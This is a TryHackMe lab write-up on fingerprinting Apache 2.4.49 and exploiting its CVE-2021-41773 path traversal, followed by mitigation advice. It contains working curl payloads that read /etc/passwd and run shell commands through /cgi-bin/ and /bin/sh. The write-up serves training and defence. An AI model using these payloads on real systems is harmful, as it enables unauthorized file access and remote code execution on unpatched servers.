# Fingerprinting the LAMP Stack & Exploiting Apache 2.4.49 Path Traversal (CVE-2021-41773)

**Category:** Web Application Security — Reconnaissance & Known-CVE Exploitation
**Platform:** TryHackMe
**Target:** Apache/2.4.49 on `10.128.132.144:8080`

## Overview

**LAMP** (Linux, Apache, MySQL, PHP) remains one of the most widely deployed web stacks, and fingerprinting each layer is the first step of any engagement against it. This write-up covers identifying the stack via HTTP response headers and error page behavior, then connects that fingerprint directly to a specific, high-impact vulnerability: **CVE-2021-41773**, a path-traversal flaw in Apache HTTP Server 2.4.49 that — when `mod_cgi` is enabled — escalates to full **Remote Code Execution**.

## 1. Fingerprinting the LAMP Stack

**Identifying the web server and exact version:**
```bash
curl -I http://10.128.132.144:8080/
```
Result: the `Server` header directly discloses `Server: Apache/2.4.49 (Unix)`. This single header is often enough to go straight to a CVE search — **Apache 2.4.49 is a specifically notable version**, as it is the release in which CVE-2021-41773 was introduced (and briefly left unpatched before 2.4.50).

**Confirming via error page behavior:**
```bash
curl -v http://10.128.132.144:8080/nonexistent 2>&1
```
Default Apache 404 error pages typically include a footer line disclosing the server software and version, corroborating the `Server` header — useful in cases where the header itself has been stripped or altered, since the footer is easy to overlook when hardening a server.

**Checking for `mod_cgi` exposure:**
```bash
curl -v http://10.128.132.144:8080/cgi-bin/ 2>&1
```
A response (rather than a flat 404) from `/cgi-bin/` confirms that **`mod_cgi` is enabled and the CGI script alias is active** — the specific precondition that turns CVE-2021-41773 from "read arbitrary files" into "execute arbitrary commands."

## 2. The Vulnerability — CVE-2021-41773

Apache HTTP Server 2.4.49 introduced a regression in how it normalizes URL paths before mapping them to the filesystem. By URL-encoding path-traversal sequences (`%2e%2e/` for `../`), an attacker can escape the intended document root and both **read arbitrary files** outside the web root, and — critically — if `mod_cgi` is enabled for an aliased path (like the default `/cgi-bin/`), **execute arbitrary OS commands**.

**Path traversal (file read) — proof of concept:**
```bash
curl --path-as-is http://10.128.132.144:8080/cgi-bin/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd
```
`--path-as-is` is required because `curl` would otherwise normalize the encoded `../` sequences itself before sending the request, defeating the exploit before it ever reaches the server.

**Remote Code Execution — via `mod_cgi`:**
```bash
curl --path-as-is -d 'echo Content-Type: text/plain; echo; id' \
  'http://10.128.132.144:8080/cgi-bin/%2e%2e/%2e%2e/%2e%2e/%2e%2e/bin/sh'
```
By traversing to and invoking `/bin/sh` through the CGI alias, attacker-supplied shell commands (sent in the POST body) are executed directly on the server, with the output returned in the HTTP response — a successful `id` output confirming full command execution.

## Key Takeaways

- **The `Server` header alone can take a reconnaissance finding straight to a named CVE.** Apache 2.4.49 is specific and recent enough that fingerprinting it is effectively the same action as identifying a known RCE vulnerability — version numbers matter far more than they might seem to at first glance.
- **A vulnerability's real-world severity depends on surrounding configuration, not just the code flaw itself.** CVE-2021-41773 is "just" a path-traversal bug on its own, but becomes full RCE specifically when `mod_cgi` is enabled for an aliased path — checking for that precondition (`/cgi-bin/` responsiveness) is what turns a read primitive into a write/execute primitive.
- **`curl --path-as-is` is essential when testing URL-encoded path traversal** — without it, the client itself silently defeats the exploit by normalizing the payload before it's ever sent.
- **This CVE is a textbook example of a narrow regression window** — it was introduced in 2.4.49 specifically and patched in 2.4.50/2.4.51, underscoring why tracking exact point-release versions (not just major.minor) matters during both offense and patch management.

## Mitigation

- Patch Apache HTTP Server to **2.4.51 or later** immediately — this is a narrow-window, well-known CVE with public exploit code, making unpatched instances a near-guaranteed target.
- Disable `mod_cgi` wherever CGI execution is not explicitly required.
- Apply the principle of least privilege to the web server process account, limiting the blast radius of any RCE that does occur.
- Deploy a WAF rule set that detects and blocks URL-encoded path-traversal sequences (`%2e%2e/`, double-encoded variants) regardless of the specific CVE.
- Regularly audit exposed `Server` headers and default error-page footers, and suppress version disclosure (`ServerTokens Prod`, `ServerSignature Off`) as defense-in-depth even on patched systems.

## Tools Used

- `curl` — fingerprinting, path-traversal proof-of-concept, and RCE exploitation (`--path-as-is`, `-v`, `-I`, `-d`)

---
*Write-up by Fathy Nasef — Red Team / Penetration Testing practice notes.*
